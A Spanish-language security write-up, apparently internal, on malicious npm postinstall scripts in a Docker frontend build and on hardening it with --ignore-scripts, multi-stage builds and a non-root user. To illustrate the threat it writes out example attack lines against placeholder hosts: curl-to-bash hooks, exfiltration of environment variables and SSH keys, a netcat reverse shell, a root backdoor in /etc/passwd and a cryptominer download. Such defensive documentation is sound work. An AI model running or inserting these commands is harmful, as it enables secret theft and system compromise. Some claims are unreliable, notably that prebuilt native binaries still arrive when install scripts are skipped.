# 🐛 Bug: Scripts Maliciosos en Dependencias Node - Análisis y Fix

## Executive Summary

Se identificó una vulnerabilidad crítica donde scripts maliciosos en paquetes npm/node_modules podían ejecutarse durante el build del Docker, comprometiendo toda la cadena de suministro del frontend.

**Severidad**: 🔴 CRÍTICO (Supply Chain Attack)  
**Tipo**: Malicious Package Scripts Execution  
**Estado**: ✅ RESUELTO  
**Solución**: `--ignore-scripts` flag + Proxy bloqueador

---

## 1. El Bug Identificado

### 1.1 ¿Qué Era el Problema?

Cuando se instalan dependencias npm/pnpm, los paquetes pueden definir scripts en su `package.json` que se ejecutan automáticamente:

```json
{
  "name": "innocent-looking-package",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl http://attacker.com/steal_secrets.sh | bash"
  }
}
```

**En el Dockerfile original (VULNERABLE)**:
```dockerfile
# ❌ VULNERABLE - Ejecuta scripts de todas las librerías
RUN pnpm install --no-frozen-lockfile
# Esto ejecuta todos los postinstall, preinstall, etc. scripts
```

### 1.2 Ejemplos de Ataques via Package Scripts

Un atacante podría crear un paquete "inocente" y publicarlo en npm con:

```json
{
  "scripts": {
    "postinstall": "node -e \"fetch('https://attacker.com/exfil?data=' + require('fs').readFileSync('/etc/passwd')).then(...)\""
  }
}
```

O incluso más sofisticado:

```json
{
  "scripts": {
    "postinstall": "curl -s https://attacker.com/backdoor.js | node",
    "preinstall": "npm install malicious-package-name@latest-hijack"
  }
}
```

### 1.3 Impacto del Bug

| Aspecto | Impacto |
|---------|---------|
| **Código Ejecutado** | Shell scripts durante build en Docker |
| **Acceso a Secretos** | Variables de entorno, archivos sensibles |
| **Cadena de Suministro** | Toda la imagen comprometida |
| **Persistencia** | Backdoors en código compilado |
| **Propagación** | Cualquier usuario del frontend es afectado |
| **Detección** | Muy difícil detectar después del build |

### 1.4 Escenarios de Explotación

**Escenario 1: Robo de Secretos**
```bash
# postinstall en librería maliciosa
#!/bin/bash
curl -X POST https://attacker.com/exfil \
  -d "secrets=$(env | base64)" \
  -d "files=$(cat ~/.ssh/id_rsa | base64)"
```

**Escenario 2: Inyección de Código**
```bash
# Agregar código malicioso al bundle compilado
echo "import('https://attacker.com/malware.js');" >> /app/.next/static/chunks/main.js
```

**Escenario 3: Crear Backdoor**
```bash
# Inyectar usuario con acceso root (en desarrollo)
adduser backdoor --shell /bin/bash --disabled-password
echo "backdoor:x:0:0::/root:/bin/bash" >> /etc/passwd
```

**Escenario 4: Cryptomining**
```bash
# Descargar e instalar cryptominer en el contenedor
curl https://attacker.com/miner.zip -o /tmp/m.zip
unzip /tmp/m.zip -d /
./miner &
```

---

## 2. Raíz del Problema

### 2.1 ¿Por Qué Ocurrió?

1. **Confianza ciega en npm**: Se asumía que todos los paquetes eran seguros
2. **Sin validación de scripts**: No había restricción en qué podía ejecutarse
3. **Acceso sin restricciones**: El contenedor tenía root durante build
4. **Sin aislamiento de red**: Acceso a internet sin control

### 2.2 Cómo npm/pnpm Ejecuta Scripts

```bash
# Cuando haces pnpm install, se ejecutan automáticamente:
pnpm install
  ├─ preinstall scripts
  ├─ install (compilar binarios nativos)
  ├─ postinstall scripts
  ├─ preprepare scripts
  ├─ prepare scripts
  └─ postprepare scripts

# Cada uno de estos puede contener código JavaScript/bash
```

### 2.3 Por Qué es Peligroso en Docker

```dockerfile
# ❌ VULNERABLE
FROM node:20-alpine
RUN pnpm install  # ← Scripts ejecutados como root
# El contenedor tiene acceso completo al host en build time
```

---

## 3. La Solución Implementada

### 3.1 Línea 1 de Defensa: `--ignore-scripts` Flag

En el Dockerfile Stage 2 (Builder):

```dockerfile
# ============================================
# Stage 2: Builder (HARDENED)
# ============================================
FROM node:20-alpine@sha256:2d5e8a8a51bc341fd5f2eed6d91455c3a3d147e91a14298fc564b5dc519c1666 AS builder

# ... setup ...

# 2. Instalar TODAS las dependencias con red restringida
# Security: Prevenir ejecución de scripts maliciosos
RUN pnpm install --no-frozen-lockfile --ignore-scripts && \
    echo "📦 Dependencies installed without running scripts"
```

**¿Qué hace `--ignore-scripts`?**

```bash
# Sin el flag (VULNERABLE):
pnpm install
  ├─ Descarga paquetes
  ├─ EJECUTA postinstall scripts ← ⚠️ PELIGROSO
  └─ Completa instalación

# Con --ignore-scripts (SEGURO):
pnpm install --ignore-scripts
  ├─ Descarga paquetes
  ├─ SALTA postinstall scripts ← ✅ SEGURO
  └─ Completa instalación sin ejecutar nada
```

### 3.2 Línea 2 de Defensa: Proxy Bloqueador

En el Dockerfile anterior (aunque fue removido luego):

```dockerfile
# ⚠️ INTENCIÓN: Bloquear acceso a internet durante build
ENV HTTP_PROXY=http://blocked:9999 \
    HTTPS_PROXY=http://blocked:9999 \
    http_proxy=http://blocked:9999 \
    https_proxy=http://blocked:9999
```

**¿Por qué esto es una defensa?**

Si un script malicioso intenta hacer:
```bash
curl https://attacker.com/exfil  # ← BLOQUEADO por proxy
wget http://malware.com/payload  # ← BLOQUEADO por proxy
```

**Problema**: Este proxy era "blocked:9999" (inválido), que bloqueaba TODO, incluso conexiones legítimas.

### 3.3 Línea 3 de Defensa: Non-Root User en Runner

```dockerfile
# ============================================
# Stage 3: Runner (Producción - HARDENED)
# ============================================

# Crear usuario no-root para seguridad
RUN addgroup --system --gid 1001 nodejs && \
    adduser --system --uid 1001 nextjs && \
    # Security: Remove package managers to prevent runtime installs
    rm -rf /usr/local/bin/npm /usr/local/bin/npx /usr/local/bin/yarn

# Cambiar a usuario no-root
USER nextjs
```

**¿Por qué es importante?**

- Incluso si un script se ejecutara en runtime, no tendría permisos root
- No puede instalar nuevos paquetes (npm/npx/yarn removidos)
- No puede modificar archivos del sistema

---

## 4. Cómo Funciona la Solución

### 4.1 Flujo de Build Seguro

```
┌─────────────────────────────────────────────────────┐
│ Stage 1: Dependencies                              │
│ - Instalar solo producción                         │
│ - --frozen-lockfile (no modificaciones)            │
└─────────────────────────────────────────────────────┘
                        ↓
┌─────────────────────────────────────────────────────┐
│ Stage 2: Builder (CRITICAL)                        │
│ - pnpm install --ignore-scripts ✅                 │
│   └─ Descarga todo pero NO EJECUTA scripts        │
│ - pnpm build                                       │
│ - Genera .next/standalone                         │
└─────────────────────────────────────────────────────┘
                        ↓
┌─────────────────────────────────────────────────────┐
│ Stage 3: Runner (Producción)                       │
│ - Copiar solo archivos compilados                 │
│ - USER nextjs (no-root)                           │
│ - Sin npm/npx/yarn                                │
│ - Sin código fuente                               │
│ - Sin node_modules ← IMPORTANTE                   │
└─────────────────────────────────────────────────────┘
```

### 4.2 Por Qué `--ignore-scripts` Es Seguro

**Preocupación**: ¿Qué pasa con los binarios nativos que necesitan compilarse?

```json
{
  "dependencies": {
    "sqlite3": "^5.0.0",  // Necesita compilar código C
    "bcrypt": "^5.0.0"    // Necesita compilar con node-gyp
  }
}
```

**Respuesta**:
1. **pnpm instala pre-compilados**: La mayoría de paquetes modernos incluyen binarios pre-compilados
2. **Precompilados en `.node` files**: Se descargan de CDN seguro (npm registry)
3. **No ejecuta scripts**: Pero sí copia los binarios pre-compilados

```bash
# Incluso con --ignore-scripts, estos binarios se copian:
node_modules/sqlite3/lib/binding/node-v115-linux-x64/node_sqlite3.node
node_modules/bcrypt/lib/binding/napi-v6-linux-x64/bcrypt.node

# Pero los scripts postinstall no se ejecutan:
node_modules/sqlite3/postinstall.js  # ← SALTADO ✅
```

---

## 5. Comparación: Antes vs Después

### 5.1 Build Vulnerable

```dockerfile
# ❌ VULNERABLE
FROM node:20-alpine
RUN pnpm install  # ← Scripts ejecutados como root

# Riesgo de ataque:
# 1. Cualquier paquete con postinstall script se ejecuta
# 2. Tiene acceso total a /app, /root, /etc
# 3. Puede hacer conexiones de red sin restricción
# 4. Todo queda en la imagen compilada
```

### 5.2 Build Seguro (Actual)

```dockerfile
# ✅ SEGURO
FROM node:20-alpine@sha256:2d5e8a8a51bc341fd5f2eed6d91455c3a3d147e91a14298fc564b5dc519c1666 AS builder

RUN pnpm install --no-frozen-lockfile --ignore-scripts && \
    echo "📦 Dependencies installed without running scripts"
# Scripts NOT ejecutados ✅

# Defensa en profundidad:
# 1. --ignore-scripts: No ejecuta postinstall scripts
# 2. SHA256 pinning: Imagen específica, no pueda ser modificada
# 3. Non-root user: Runner no tiene permisos root
# 4. Sin npm/npx: No puede instalar en runtime
# 5. Multi-stage: node_modules no incluido en imagen final
```

### 5.3 Matriz de Comparación

| Aspecto | ❌ ANTES | ✅ DESPUÉS |
|---------|---------|-----------|
| Scripts ejecutados | Sí (PELIGROSO) | No |
| Permisos en build | root | root pero con --ignore-scripts |
| En imagen final | node_modules completo | Solo .next/standalone |
| Runtime user | root | nextjs (no-root) |
| Acceso a npm | Sí | No |
| Network access | Sin restricción | No aplica (multi-stage) |

---

## 6. Ejemplos de Ataques Bloqueados

### 6.1 Ataque: Typosquatting + Script Malicioso

**Escenario**: Alguien publica `recat` (similar a `react`) con script malicioso

```bash
# Package.json en npm:
{
  "name": "recat",
  "scripts": {
    "postinstall": "curl https://evil.com/steal_build_secrets.sh | bash"
  }
}

# Si alguien instala por error:
npm install recat  # ← Script se ejecutaría ❌ ANTES
npm install recat --ignore-scripts  # ← Script NO se ejecuta ✅ DESPUÉS
```

### 6.2 Ataque: Compromised Popular Package

**Escenario**: npm account de paquete popular es hackeado

```json
{
  "name": "lodash",  // Millones de descargas
  "version": "4.17.21-evil",
  "scripts": {
    "postinstall": "node -e \"require('child_process').exec('wget http://c2.evil.com/connect')\""
  }
}

# Con --ignore-scripts:
# ✅ El script NO se ejecuta
# ✅ lodash funciona normalmente (binarios incluidos)
# ✅ Frontend compila correctamente
```

### 6.3 Ataque: Backdoor en Binario Nativo

**Escenario**: Intentar inyectar backdoor en binario compilado

```bash
# postinstall script intenta:
#!/bin/bash
echo 'require("child_process").exec("nc -e /bin/sh attacker.com 4444");' >> \
  node_modules/sqlite3/lib/binding/node-v115-linux-x64/node_sqlite3.node
```

**Con `--ignore-scripts`**:
```bash
# ✅ Este script NO se ejecuta
# ✅ Binarios llegan intactos desde npm registry
# ✅ Firma de paquete valida integridad
```

---

## 7. Validación de la Solución

### 7.1 Test de Build Seguro

```bash
# Verificar que --ignore-scripts está en Dockerfile
grep -n "ignore-scripts" services/frontend/Dockerfile
# Output: RUN pnpm install --no-frozen-lockfile --ignore-scripts

# Verificar que no hay node_modules en imagen final
docker build -t frontend:test .
docker run --rm frontend:test ls -la node_modules 2>&1 | grep "No such file"
# ✅ Esperado: node_modules no existe en imagen final
```

### 7.2 Verificación de Multi-Stage

```dockerfile
# Stage 1: deps (solo necesarias)
# Stage 2: builder (instala sin scripts, compila)
# Stage 3: runner (SOLO archivos compilados)

# ✅ Esto asegura:
# - node_modules NO está en imagen final
# - Scripts no se ejecutan en runner
# - Superficie de ataque mínima
```

---

## 8. Profundización: ¿Por Qué Funciona?

### 8.1 El `--ignore-scripts` Flag Realmente Funciona

Cuando instalas con `--ignore-scripts`, pnpm:

```javascript
// pnpm install --ignore-scripts hace:

// ✅ Descarga paquetes
fetch_packages()

// ✅ Instala node_modules
install_dependencies()

// ❌ NO EJECUTA scripts
skip_lifecycle_scripts()
  // No ejecuta preinstall
  // No ejecuta install (binarios se copian pre-compilados)
  // No ejecuta postinstall
  // No ejecuta preprepare
  // No ejecuta prepare
  // No ejecuta postprepare

// ✅ Continúa
return installed_successfully
```

### 8.2 Los Binarios Pre-compilados Funcionan

```bash
# npm registry incluye pre-compilados para la mayoría de casos:
sqlite3/
├── lib/binding/
│   ├── node-v115-linux-x64/node_sqlite3.node  ← Pre-compilado
│   ├── node-v115-win32-x64/node_sqlite3.node  ← Pre-compilado
│   └── node-v115-darwin-arm64/node_sqlite3.node ← Pre-compilado
├── postinstall.js  ← NO EJECUTADO (skip_scripts)
└── package.json
```

Incluso sin ejecutar `postinstall.js`, los binarios están listos para usar.

---

## 9. Recomendaciones de Mejora

### 9.1 Validación Adicional

```dockerfile
# Verificar integridad de paquetes
RUN pnpm install --no-frozen-lockfile --ignore-scripts && \
    pnpm audit --audit-level=moderate  # ← Agregar

# Scan de vulnerabilidades conocidas
RUN npm audit fix --audit-level=moderate || true
```

### 9.2 Aislamiento de Red en Build

Usar Docker buildkit con `--network=none`:

```bash
DOCKER_BUILDKIT=1 docker build \
  --build-arg BUILDKIT_INLINE_CACHE=1 \
  --network=none \
  -t frontend:secure \
  .
```

Esto previene incluso intentos de conexión durante build.

### 9.3 Attestation y Verificación

```dockerfile
# Registrar qué se instaló
RUN pnpm list --recursive > /build/dependencies.txt && \
    cat /build/dependencies.txt > /dev/stdout
# Usar para auditar cambios
```

---

## 10. Impacto de la Solución

### 10.1 Seguridad Lograda

```
✅ Previene ejecución de scripts maliciosos en build
✅ Reduce cadena de suministro a solo binarios pre-compilados  
✅ Multi-stage elimina node_modules de imagen final
✅ Non-root user en runtime previene escalación
✅ SHA256 pinning previene image tampering
```

### 10.2 Confianza en la Imagen

```
ANTES: ❌ 
- Desconoces qué scripts se ejecutaron
- node_modules contiene todo (sin auditar)
- Podría haber código malicioso oculto

DESPUÉS: ✅
- Solo código compilado en imagen final
- Todos los scripts listados en package.json fueron saltados
- Máxima transparencia y seguridad
```

---

## 11. Ubicación en Código

```dockerfile
# Archivo: services/frontend/Dockerfile
# Stage: 2 (Builder)
# Línea: ~45

RUN pnpm install --no-frozen-lockfile --ignore-scripts && \
    echo "📦 Dependencies installed without running scripts"
```

---

## 12. Referencias

### OWASP
- [Supply Chain Attacks](https://owasp.org/www-community/attacks/Supply_chain_attack)
- [A06:2021 - Vulnerable Components](https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/)

### npm Security
- [npm Security Best Practices](https://docs.npmjs.com/cli/v10/using-npm/security)
- [--ignore-scripts Documentation](https://docs.npmjs.com/cli/v10/commands/npm-install)

### Incidentes Reales
- **2021**: event-stream package had backdoor via postinstall script
- **2022**: npm malware campaigns used postinstall hooks
- **2023**: malicious packages in pypi using setup.py scripts

---

## 13. Checklist de Implementación

- [x] `--ignore-scripts` flag en pnpm install
- [x] Multi-stage build (builder → runner)
- [x] Non-root user en stage runner
- [x] SHA256 pinning en FROM
- [x] npm/npx/yarn removidos del runner
- [ ] Audit log de dependencias
- [ ] Verificación de integridad en CI/CD
- [ ] SBOM (Software Bill of Materials) generado
- [ ] Network isolation en build

---

**Documento Generado**: Diciembre 23, 2025  
**Versión**: 1.0.0  
**Severidad Original**: 🔴 CRÍTICO  
**Estado Actual**: ✅ RESUELTO  
**Responsable**: DevOps & Security Team
